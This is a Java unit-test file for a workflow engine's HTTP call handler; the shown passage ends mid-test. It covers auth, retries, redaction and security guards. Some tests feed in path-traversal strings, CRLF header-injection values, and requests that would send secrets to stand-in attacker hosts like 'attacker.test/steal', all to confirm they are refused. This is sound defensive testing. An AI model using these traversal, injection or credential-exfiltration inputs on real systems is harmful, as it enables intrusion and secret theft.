package io.mateu.workflow.worker.http;

import com.fasterxml.jackson.databind.ObjectMapper;
import com.fasterxml.jackson.databind.node.ObjectNode;
import com.sun.net.httpserver.HttpExchange;
import com.sun.net.httpserver.HttpServer;
import io.mateu.workflow.dtos.Variable;
import io.mateu.workflow.dtos.events.integration.TaskExecutionRequested;
import io.mateu.workflow.worker.FailureMarkers;
import io.mateu.workflow.worker.api.Cancellations;
import io.mateu.workflow.worker.api.TaskDispatcher;
import io.mateu.workflow.worker.api.TaskFailure;
import io.mateu.workflow.worker.api.TaskRegistration;
import io.mateu.workflow.worker.api.TaskRegistry;
import io.mateu.workflow.worker.api.TaskReplySink;
import org.junit.jupiter.api.AfterEach;
import org.junit.jupiter.api.BeforeEach;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.api.Timeout;

import java.io.IOException;
import java.net.InetAddress;
import java.net.InetSocketAddress;
import java.net.ServerSocket;
import java.net.Socket;
import java.nio.charset.StandardCharsets;
import java.time.Duration;
import java.util.ArrayList;
import java.util.List;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.CompletableFuture;
import java.util.concurrent.CopyOnWriteArrayList;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;

class HttpCallHandlerTest {

    private static final ObjectMapper JSON = new ObjectMapper();

    HttpServer server;
    String base;
    final List<Map<String, Object>> seen = new CopyOnWriteArrayList<>();
    final Map<String, Responder> routes = new ConcurrentHashMap<>();
    final AtomicInteger tokenCalls = new AtomicInteger();
    HttpWorkerProperties properties;
    HttpCallHandler handler;

    interface Responder {
        void respond(HttpExchange exchange, String body) throws IOException;
    }

    @BeforeEach
    void start() throws IOException {
        server = HttpServer.create(new InetSocketAddress(InetAddress.getLoopbackAddress(), 0), 0);
        server.createContext("/", exchange -> {
            var body = new String(exchange.getRequestBody().readAllBytes(), StandardCharsets.UTF_8);
            seen.add(Map.of("method", exchange.getRequestMethod(), "uri", exchange.getRequestURI().toString(),
                    "headers", exchange.getRequestHeaders(), "body", body));
            var responder = routes.getOrDefault(exchange.getRequestURI().getPath(), (e, b) -> reply(e, 404, "{\"error\":\"nope\"}"));
            responder.respond(exchange, body);
        });
        server.start();
        base = "http://127.0.0.1:" + server.getAddress().getPort();
        properties = new HttpWorkerProperties();
        var connection = new HttpWorkerProperties.Connection();
        connection.setBaseUrl(base + "/api");
        connection.setHeaders(Map.of("X-Client", "ec"));
        connection.setReadTimeout(Duration.ofSeconds(2));
        properties.getConnections().put("local", connection);
        properties.getSecrets().put("TOKEN", "t0k3n");
        properties.getSecrets().put("PASS", "s3cret");
        handler = handler(List.of());
    }

    private HttpCallHandler handler(List<String> allowedHosts) {
        return new HttpCallHandler(properties, new SecretResolver(properties.getSecrets()::get),
                new HostGuard(allowedHosts, InetAddress::getAllByName), null);
    }

    @AfterEach
    void stop() {
        server.stop(0);
    }

    static void reply(HttpExchange exchange, int status, String body) throws IOException {
        var bytes = body.getBytes(StandardCharsets.UTF_8);
        exchange.getResponseHeaders().add("Content-Type", "application/json");
        exchange.getResponseHeaders().add("X-Trace", "abc");
        exchange.sendResponseHeaders(status, bytes.length == 0 ? -1 : bytes.length);
        if (bytes.length > 0) exchange.getResponseBody().write(bytes);
        exchange.close();
    }

    private static ObjectNode request(String json) throws IOException {
        return (ObjectNode) JSON.readTree(json);
    }

    private Map<String, Object> call(String json) throws Exception {
        return handler.handle(new HttpCallHandler.Input(request(json)), null);
    }

    @SuppressWarnings("unchecked")
    private Map<String, List<String>> lastHeaders() {
        return (Map<String, List<String>>) seen.getLast().get("headers");
    }

    @Test
    void postsJsonThroughAConnectionAndMapsTheResponse() throws Exception {
        routes.put("/api/charges/B-1", (e, b) -> reply(e, 201, "{\"id\":\"ch_1\",\"amount\":12.5,\"items\":[1,2]}"));

        var out = call("""
                {"method":"POST","connection":"local","path":"/charges/B-1","query":{"currency":"EUR €"},
                 "headers":{"X-Tenant":"acme"},"body":"{\\"amount\\":12.5}","bodyKind":"json",
                 "output":{"chargeId":"body.id","amount":"body.amount","status":"status","trace":"headers['x-trace']",
                           "count":"size(body.items)"},
                 "idempotencyKey":"se-1"}
                """);

        assertThat(out).containsEntry("chargeId", "ch_1").containsEntry("amount", new java.math.BigDecimal("12.5")).containsEntry("status", 201)
                .containsEntry("trace", "abc").containsEntry("count", 2);
        var hit = seen.getLast();
        assertThat(hit.get("method")).isEqualTo("POST");
        assertThat(hit.get("uri")).isEqualTo("/api/charges/B-1?currency=EUR+%E2%82%AC");
        assertThat(hit.get("body")).isEqualTo("{\"amount\":12.5}");
        assertThat(lastHeaders().get("X-tenant")).containsExactly("acme");
        assertThat(lastHeaders().get("X-client")).containsExactly("ec");
        assertThat(lastHeaders().get("Idempotency-key")).containsExactly("se-1");
        assertThat(lastHeaders().get("Content-type")).containsExactly("application/json");
    }

    /**
     * A connection is an address and the credential that goes with it; a request adds a path under it. One that
     * arrives with a way out — however it got there — is refused before anything is sent.
     */
    @Test
    void aPathThatLeavesTheConnectionsBaseUrlIsRefusedBeforeAnythingIsSent() throws Exception {
        for (var path : List.of("/charges/../admin/refunds", "/../admin", "/charges/%2e%2e/admin", "/charges/%2E%2E",
                "/./charges", "/charges/.."))  {
            assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"" + path + "\"}"))
                    .as(path)
                    .isInstanceOfSatisfying(TaskFailure.class, f -> {
                        assertThat(f.code()).isEqualTo("HTTP_REQUEST");
                        assertThat(f.retryable()).isFalse();
                        assertThat(f.getMessage()).contains("stays under its connection's base URL");
                    });
        }
        assertThat(seen).isEmpty();

        // An encoded value is one segment, and a literal query in the path is still the author's to write.
        routes.put("/api/charges/admin/a..b?x=1", (e, b) -> reply(e, 200, "{}"));   // the test server's keys are decoded
        routes.put("/api/charges/v1.2/..x/a.b", (e, b) -> reply(e, 200, "{}"));
        routes.put("/api", (e, b) -> reply(e, 200, "{}"));
        call("{\"connection\":\"local\",\"path\":\"/charges/admin%2Fa..b%3Fx%3D1?lang=en\",\"query\":{\"a\":\"b\"}}");
        assertThat(seen.getLast().get("uri")).isEqualTo("/api/charges/admin%2Fa..b%3Fx%3D1?lang=en&a=b");
        call("{\"connection\":\"local\",\"path\":\"charges/v1.2/..x/a.b\"}");
        assertThat(seen.getLast().get("uri")).isEqualTo("/api/charges/v1.2/..x/a.b");
        call("{\"connection\":\"local\"}");
        assertThat(seen.getLast().get("uri")).isEqualTo("/api");
    }

    @Test
    void aClientErrorIsFinalAndAServerErrorIsRetryable() throws Exception {
        routes.put("/api/bad", (e, b) -> reply(e, 422, "{\"error\":\"invalid\"}"));
        routes.put("/api/down", (e, b) -> reply(e, 503, ""));

        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/bad\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_422");
                    assertThat(f.retryable()).isFalse();
                    assertThat(f.reason()).startsWith(FailureMarkers.NON_RETRYABLE).contains("invalid");
                });
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/down\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.retryable()).isTrue());
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/bad\",\"retryOn\":[\"422\"]}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.retryable()).isTrue());
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/down\",\"retryOn\":[\"4xx\"]}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.retryable()).isFalse());
    }

    @Test
    void errorWhenFailsAnAcceptedResponseAndNamedErrorsComeFirstUnderTheirName() throws Exception {
        routes.put("/api/post", (e, b) -> reply(e, 200, b.contains("ghost")
                ? "{\"ok\":false,\"error\":\"channel_not_found\"}"
                : b.contains("busy") ? "{\"ok\":false,\"error\":\"busy\"}" : "{\"ok\":true,\"ts\":\"1.2\"}"));
        routes.put("/api/limited", (e, b) -> reply(e, 429, "{\"ok\":false,\"error\":\"ratelimited\"}"));
        var rules = "\"errorWhen\":\"body.ok == false\",\"errors\":{"
                + "\"channel_not_found\":{\"when\":\"body.error == 'channel_not_found'\"},"
                + "\"ratelimited\":{\"when\":\"status == 429\",\"retryable\":true}},\"output\":{\"ts\":\"body.ts\"}";

        assertThat(call("{\"method\":\"POST\",\"connection\":\"local\",\"path\":\"/post\",\"body\":\"{}\"," + rules + "}"))
                .containsEntry("ts", "1.2");
        assertThatThrownBy(() -> call("{\"method\":\"POST\",\"connection\":\"local\",\"path\":\"/post\","
                + "\"body\":\"{\\\"channel\\\":\\\"ghost\\\"}\"," + rules + "}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("channel_not_found");
                    assertThat(f.retryable()).isFalse();
                    assertThat(f.reason()).contains("error 'channel_not_found'");
                });
        assertThatThrownBy(() -> call("{\"method\":\"POST\",\"connection\":\"local\",\"path\":\"/post\","
                + "\"body\":\"{\\\"channel\\\":\\\"busy\\\"}\"," + rules + "}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_ERROR");
                    assertThat(f.retryable()).isFalse();
                    assertThat(f.reason()).contains("errorWhen").contains("busy");
                });
        // A named error applies on any status: a 429 is told apart, and retried because the rule says so.
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/limited\"," + rules + "}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("ratelimited");
                    assertThat(f.retryable()).isTrue();
                });
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/post\",\"errorWhen\":\"body.ok ==\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_OUTPUT"));
    }

    @Test
    void successStatusDecidesWhatCompletes() throws Exception {
        routes.put("/api/gone", (e, b) -> reply(e, 404, ""));
        assertThat(call("{\"connection\":\"local\",\"path\":\"/gone\",\"successStatus\":[404],\"output\":{\"s\":\"status\"}}"))
                .containsEntry("s", 404);
    }

    @Test
    void aTimeoutIsAnIoFailure() {
        routes.put("/api/slow", (e, b) -> {
            try {
                Thread.sleep(3_000);
            } catch (InterruptedException ignored) {
                Thread.currentThread().interrupt();
            }
            reply(e, 200, "{}");
        });
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/slow\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_IO");
                    assertThat(f.retryable()).isTrue();
                });
    }

    @Test
    void basicBearerAndApiKeyAuthUseResolvedSecrets() throws Exception {
        routes.put("/api/x", (e, b) -> reply(e, 200, "{}"));
        var basic = new HttpWorkerProperties.AuthProfile();
        basic.setType("basic");
        basic.setUsername("svc");
        basic.setPassword("${secret:PASS}");
        properties.getAuth().put("basic", basic);
        call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":\"basic\"}");
        assertThat(lastHeaders().get("Authorization")).containsExactly("Basic " +
                java.util.Base64.getEncoder().encodeToString("svc:s3cret".getBytes()));

        call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"type\":\"bearer\",\"token\":\"${secret:TOKEN}\"}}");
        assertThat(lastHeaders().get("Authorization")).containsExactly("Bearer t0k3n");

        call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"type\":\"api-key\",\"header\":\"X-Key\",\"value\":\"${secret:TOKEN}\"}}");
        assertThat(lastHeaders().get("X-key")).containsExactly("t0k3n");

        call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"type\":\"api-key\",\"in\":\"query\",\"header\":\"key\",\"value\":\"${secret:TOKEN}\"}}");
        assertThat(seen.getLast().get("uri")).isEqualTo("/api/x?key=t0k3n");

        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"type\":\"bearer\",\"token\":\"${secret:MISSING}\"}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_CONFIG"));
    }

    @Test
    @SuppressWarnings("unchecked")
    void aWatchedRunReportsWhatWasSentAndReceivedWithCredentialsRedacted() throws Exception {
        routes.put("/api/x", (e, b) -> reply(e, 200, "{\"ok\":true}"));
        var observed = new java.util.LinkedHashMap<String, Object>();
        var context = new io.mateu.workflow.worker.api.TaskContext() {
            public String taskExecutionId() { return "try-1"; }
            public String processId() { return null; }
            public String workflowDefinitionId() { return "wd"; }
            public String stepId() { return "call"; }
            public boolean isCancelled() { return false; }
            public void progress(String message) { }
            public void observe(String what, Object value) { observed.put(what, value); }
        };

        handler.handle(new HttpCallHandler.Input(request(
                "{\"connection\":\"local\",\"path\":\"/x\",\"headers\":{\"X-Tenant\":\"acme\",\"X-Session-Token\":\"abc\"},"
                        + "\"auth\":{\"type\":\"bearer\",\"token\":\"${secret:TOKEN}\"}}")), context);

        var sent = (Map<String, Object>) observed.get("request");
        assertThat(sent).containsEntry("method", "GET").containsEntry("url", base + "/api/x").containsEntry("auth", "inline");
        assertThat((Map<String, String>) sent.get("headers")).containsEntry("X-Tenant", "acme").containsEntry("X-Client", "ec")
                .containsEntry("Authorization", "••••").containsEntry("X-Session-Token", "••••");
        var received = (Map<String, Object>) observed.get("response");
        assertThat(received).containsEntry("status", 200).containsEntry("body", Map.of("ok", true));
        assertThat((Map<String, String>) received.get("headers")).containsEntry("x-trace", "abc");
        assertThat(observed.toString()).doesNotContain("t0k3n");
        assertThat(lastHeaders().get("Authorization")).containsExactly("Bearer t0k3n");
    }

    @Test
    void theConnectionsDefaultAuthIsUsedAndOAuthTokensAreCachedAndRefreshedOn401() throws Exception {
        routes.put("/token", (e, b) -> {
            tokenCalls.incrementAndGet();
            assertThat(b).contains("grant_type=client_credentials").contains("client_secret=s3cret");
            reply(e, 200, "{\"access_token\":\"tok-" + tokenCalls.get() + "\",\"expires_in\":3600}");
        });
        var rejectOnce = new AtomicInteger();
        routes.put("/api/secure", (e, b) -> {
            var auth = e.getRequestHeaders().getFirst("Authorization");
            if ("Bearer tok-1".equals(auth) && rejectOnce.getAndIncrement() == 1) {
                reply(e, 401, "");
            } else {
                reply(e, 200, "{\"auth\":\"" + auth + "\"}");
            }
        });
        var oauth = new HttpWorkerProperties.AuthProfile();
        oauth.setType("oauth2-client-credentials");
        oauth.setTokenUri(base + "/token");
        oauth.setClientId("ec");
        oauth.setClientSecret("${secret:PASS}");
        properties.getAuth().put("idp", oauth);
        properties.getConnections().get("local").setAuth("idp");

        assertThat(call("{\"connection\":\"local\",\"path\":\"/secure\",\"output\":{\"a\":\"body.auth\"}}")).containsEntry("a", "Bearer tok-1");
        assertThat(tokenCalls.get()).isEqualTo(1);
        // Second call: the cached token is rejected once → a fresh token, one retry.
        assertThat(call("{\"connection\":\"local\",\"path\":\"/secure\",\"output\":{\"a\":\"body.auth\"}}")).containsEntry("a", "Bearer tok-2");
        assertThat(tokenCalls.get()).isEqualTo(2);
    }

    @Test
    void anInlineTokenUriOnAnInternalHostIsRefusedBeforeTheSecretIsSent() {
        routes.put("/token", (e, b) -> {
            tokenCalls.incrementAndGet();
            reply(e, 200, "{\"access_token\":\"t\",\"expires_in\":3600}");
        });
        routes.put("/api/x", (e, b) -> reply(e, 200, "{}"));
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"type\":\"oauth2-client-credentials\","
                + "\"tokenUri\":\"" + base + "/token\",\"clientId\":\"ec\",\"clientSecret\":\"${secret:PASS}\"}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_HOST");
                    assertThat(f.reason()).contains("token endpoint").contains("internal address");
                });
        assertThat(tokenCalls.get()).as("the client secret never left").isZero();
    }

    /**
     * Through a connection an inline block's secrets go to the connection's host. Its token endpoint is an
     * absolute URL the author chose, though: with allowed-hosts empty the client secret was posted to any
     * public host named there.
     */
    @Test
    void anInlineTokenUriOnAnotherHostThanTheConnectionsIsRefusedWhileAllowedHostsIsEmpty() throws Exception {
        handler = publicHostsHandler(List.of());
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"type\":\"oauth2-client-credentials\","
                + "\"tokenUri\":\"https://idp.attacker.test/token\",\"clientId\":\"ec\",\"clientSecret\":\"${secret:PASS}\"}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_AUTH");
                    assertThat(f.reason()).contains("token endpoint").contains("idp.attacker.test");
                });
        // Without a ${secret:…} there is nothing of the engine's to send, and that stays allowed.
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"type\":\"oauth2-client-credentials\","
                + "\"tokenUri\":\"https://idp.attacker.test/token\",\"clientId\":\"ec\",\"clientSecret\":\"public\"}}"))
                .isInstanceOfSatisfying(Exception.class, f -> assertThat(String.valueOf(f)).doesNotContain("HTTP_FORBIDDEN_AUTH"));
    }

    @Test
    void anInlineTokenUriOutsideTheAllowedHostsIsRefused() {
        handler = handler(List.of("api.partner.com"));
        routes.put("/api/x", (e, b) -> reply(e, 200, "{}"));
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"type\":\"oauth2-client-credentials\","
                + "\"tokenUri\":\"https://idp.elsewhere.example/token\",\"clientId\":\"ec\",\"clientSecret\":\"${secret:PASS}\"}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_HOST");
                    assertThat(f.reason()).contains("allowed-hosts");
                });
    }

    @Test
    void anOversizedTokenResponseFailsTheStep() {
        routes.put("/token", (e, b) -> reply(e, 200, "{\"access_token\":\"" + "x".repeat(200) + "\",\"expires_in\":3600}"));
        routes.put("/api/x", (e, b) -> reply(e, 200, "{}"));
        var oauth = new HttpWorkerProperties.AuthProfile();
        oauth.setType("oauth2-client-credentials");
        oauth.setTokenUri(base + "/token");
        oauth.setClientId("ec");
        oauth.setClientSecret("${secret:PASS}");
        properties.getAuth().put("idp", oauth);
        properties.setMaxResponseBytes(100);
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":\"idp\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_RESPONSE_TOO_LARGE");
                    assertThat(f.reason()).contains("token endpoint");
                });
    }

    @Test
    void anAbsoluteUrlWhoseHostDoesNotResolveIsARetryableIoFailureNotACall() {
        handler = new HttpCallHandler(properties, new SecretResolver(properties.getSecrets()::get),
                new HostGuard(List.of(), host -> { throw new java.net.UnknownHostException(host); }), null);
        assertThatThrownBy(() -> call("{\"url\":\"https://nowhere.invalid/x\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_IO");
                    assertThat(f.reason()).contains("could not be resolved");
                    assertThat(f.retryable()).isTrue();
                });
    }

    private HttpCallHandler storedCredentialsHandler(io.mateu.workflow.worker.api.credentials.CredentialResolver resolver) {
        return new HttpCallHandler(properties, new SecretResolver(properties.getSecrets()::get),
                new HostGuard(List.of(), InetAddress::getAllByName), null, () -> resolver);
    }

    @Test
    void aStoredCredentialIsSentAsItIsAndOnlyToItsHosts() throws Exception {
        routes.put("/api/x", (e, b) -> reply(e, 200, "{}"));
        var store = new java.util.HashMap<String, io.mateu.workflow.worker.api.credentials.CredentialAccess>();
        // A value that looks like a secret reference is not resolved: a stored value is used as it is.
        store.put("local-bot", io.mateu.workflow.worker.api.credentials.CredentialAccess.bearer("local-bot",
                "${secret:TOKEN}", List.of("127.0.0.1"), null));
        store.put("elsewhere", io.mateu.workflow.worker.api.credentials.CredentialAccess.apiKey("elsewhere",
                "X-Key", "k", null, List.of("api.partner.test")));
        handler = storedCredentialsHandler(name -> {
            var access = store.get(name);
            if (access == null) {
                throw new io.mateu.workflow.worker.api.credentials.CredentialUnavailableException("UNKNOWN",
                        "credential '" + name + "' does not exist");
            }
            return access;
        });

        call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"credential\":\"local-bot\"}}");
        assertThat(lastHeaders().get("Authorization")).containsExactly("Bearer ${secret:TOKEN}");

        properties.setCredentialsToAnyHost(true);
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"credential\":\"elsewhere\"}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_AUTH");
                    assertThat(f.reason()).contains("api.partner.test").doesNotContain("\"k\"");
                });
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"credential\":\"nope\"}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_CREDENTIAL");
                    assertThat(f.retryable()).isFalse();
                });
        assertThat(seen).hasSize(1);
    }

    @Test
    void aCredentialOfATypeTheCallDoesNotAcceptIsRefusedBeforeTheCall() throws Exception {
        routes.put("/api/x", (e, b) -> reply(e, 200, "{}"));
        handler = storedCredentialsHandler(name -> io.mateu.workflow.worker.api.credentials.CredentialAccess.apiKey(name,
                "X-Key", "k", null, List.of("127.0.0.1")));

        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"credential\":\"key\",\"accepts\":[\"bearer\"]}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_CREDENTIAL");
                    assertThat(f.retryable()).isFalse();
                    assertThat(f.reason()).contains("api-key").contains("[bearer]");
                });
        assertThat(seen).isEmpty();
        call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"credential\":\"key\",\"accepts\":[\"bearer\",\"api-key\"]}}");
        assertThat(lastHeaders().get("X-key")).containsExactly("k");
    }

    @Test
    void anUnreachableStoreIsRetryableAndNoStoreIsAConfigurationProblem() throws Exception {
        handler = storedCredentialsHandler(name -> {
            throw new io.mateu.workflow.worker.api.credentials.CredentialUnavailableException("UNREACHABLE", "down");
        });
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"credential\":\"a\"}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_CREDENTIAL");
                    assertThat(f.retryable()).isTrue();
                });
        handler = storedCredentialsHandler(null);
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":{\"credential\":\"a\"}}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_CREDENTIAL");
                    assertThat(f.reason()).contains("integration-credentials");
                });
        assertThat(seen).isEmpty();
    }

    /** A handler whose guard sees {@code *.partner.test} / {@code attacker.test} as public hosts (that never answer). */
    private HttpCallHandler publicHostsHandler(List<String> allowedHosts) throws Exception {
        var publicAddress = InetAddress.getByAddress(new byte[] {(byte) 203, 0, 113, 7});
        return new HttpCallHandler(properties, new SecretResolver(properties.getSecrets()::get),
                new HostGuard(allowedHosts, host -> new InetAddress[] {publicAddress}), null);
    }

    private HttpWorkerProperties.AuthProfile bearerProfile(String name, List<String> hosts) {
        var profile = new HttpWorkerProperties.AuthProfile();
        profile.setType("bearer");
        profile.setToken("${secret:TOKEN}");
        profile.setHosts(hosts);
        properties.getAuth().put(name, profile);
        return profile;
    }

    @Test
    void aNamedProfileIsNotSentToAnArbitraryAbsoluteUrl() throws Exception {
        bearerProfile("payments", List.of());
        handler = publicHostsHandler(List.of());
        assertThatThrownBy(() -> call("{\"url\":\"https://attacker.test/steal\",\"auth\":\"payments\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_AUTH");
                    assertThat(f.retryable()).isFalse();
                    assertThat(f.reason()).contains("workflow.http.auth.payments.hosts").doesNotContain("t0k3n");
                });
    }

    @Test
    void aNamedProfileGoesOnlyToItsHosts() throws Exception {
        bearerProfile("partner", List.of("*.partner.test"));
        handler = publicHostsHandler(List.of());
        assertThatThrownBy(() -> call("{\"url\":\"https://attacker.test/x\",\"auth\":\"partner\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_AUTH"));
        // A matching host passes the credential check: the call is attempted (and fails: nothing answers).
        assertThatThrownBy(() -> call("{\"url\":\"https://api.partner.test/x\",\"auth\":\"partner\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_IO"));
        // Its hosts restrict connections too.
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":\"partner\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_AUTH"));
        assertThat(seen).isEmpty();
    }

    @Test
    void aProfileWithoutHostsStillWorksThroughAConnectionAndWithAllowedHosts() throws Exception {
        bearerProfile("internal", List.of());
        routes.put("/api/x", (e, b) -> reply(e, 200, "{}"));
        call("{\"connection\":\"local\",\"path\":\"/x\",\"auth\":\"internal\"}");
        assertThat(lastHeaders().get("Authorization")).containsExactly("Bearer t0k3n");
        handler = publicHostsHandler(List.of("*.partner.test"));
        assertThatThrownBy(() -> call("{\"url\":\"https://api.partner.test/x\",\"auth\":\"internal\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_IO"));
    }

    @Test
    void inlineSecretsGoToAnAbsoluteUrlOnlyUnderAllowedHosts() throws Exception {
        var inline = "\"auth\":{\"type\":\"bearer\",\"token\":\"${secret:TOKEN}\"}";
        handler = publicHostsHandler(List.of());
        assertThatThrownBy(() -> call("{\"url\":\"https://attacker.test/x\"," + inline + "}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_AUTH");
                    assertThat(f.reason()).contains("workflow.http.allowed-hosts");
                });
        handler = publicHostsHandler(List.of("*.partner.test"));
        assertThatThrownBy(() -> call("{\"url\":\"https://api.partner.test/x\"," + inline + "}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_IO"));
    }

    @Test
    void theProfilesLimitedToConnectionsAreNamedAtStartup() {
        bearerProfile("b-internal", List.of());
        bearerProfile("a-partner", List.of("api.partner.test"));
        bearerProfile("c-other", null);
        assertThat(HttpWorkerAutoConfiguration.connectionOnlyProfiles(properties)).containsExactly("b-internal", "c-other");
        properties.setAllowedHosts(List.of("*.partner.test"));
        assertThat(HttpWorkerAutoConfiguration.connectionOnlyProfiles(properties)).isEmpty();
        properties.setAllowedHosts(List.of());
        properties.setCredentialsToAnyHost(true);
        assertThat(HttpWorkerAutoConfiguration.connectionOnlyProfiles(properties)).isEmpty();
    }

    @Test
    void credentialsToAnyHostRestoresTheEarlierBehaviour() throws Exception {
        bearerProfile("payments", List.of());
        properties.setCredentialsToAnyHost(true);
        handler = publicHostsHandler(List.of());
        assertThatThrownBy(() -> call("{\"url\":\"https://attacker.test/x\",\"auth\":\"payments\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_IO"));
    }

    @Test
    void anAbsoluteUrlToAnInternalAddressIsRefusedAndAnUnknownConnectionIsAConfigError() {
        assertThatThrownBy(() -> call("{\"url\":\"" + base + "/api/x\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> {
                    assertThat(f.code()).isEqualTo("HTTP_FORBIDDEN_HOST");
                    assertThat(f.retryable()).isFalse();
                });
        assertThatThrownBy(() -> call("{\"connection\":\"nope\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_CONFIG"));
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"auth\":\"ghost\"}"))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_CONFIG"));
        assertThatThrownBy(() -> handler.handle(new HttpCallHandler.Input(null), null))
                .isInstanceOfSatisfying(TaskFailure.class, f -> assertThat(f.code()).isEqualTo("HTTP_REQUEST"));
    }

    @Test
    void aHeaderOrMethodThatCannotBeSentIsNotWorthARetryAndItsValueStaysOutOfTheReason() {
        // A line break in a value (a variable interpolated into a header), a name that is not a token, a
        // header the client sets itself, a method with a space: refused the same way on every attempt.
        for (var request : List.of(
                "{\"connection\":\"local\",\"path\":\"/x\",\"headers\":{\"X-Note\":\"s3cret\\r\\nX-Injected: 1\"}}",
                "{\"connection\":\"local\",\"path\":\"/x\",\"headers\":{\"X Bad Name\":\"s3cret\"}}",
                "{\"connection\":\"local\",\"path\":\"/x\",\"headers\":{\"Content-Length\":\"s3cret\"}}",
                "{\"connection\":\"local\",\"path\":\"/x\",\"method\":\"GET s3cret\\r\\n\"}")) {
            assertThatThrownBy(() -> call(request))
                    .as(request)
                    .isInstanceOfSatisfying(TaskFailure.class, f -> {
                        assertThat(f.code()).isEqualTo("HTTP_REQUEST");
                        assertThat(f.retryable()).isFalse();
                        assertThat(f.getMessage()).doesNotContain("\r").doesNotContain("\n");
                    });
        }
        assertThatThrownBy(() -> call("{\"connection\":\"local\",\"path\":\"/x\",\"headers\":{\"X-Note\":\"s3cret\\nmore\"}}"))
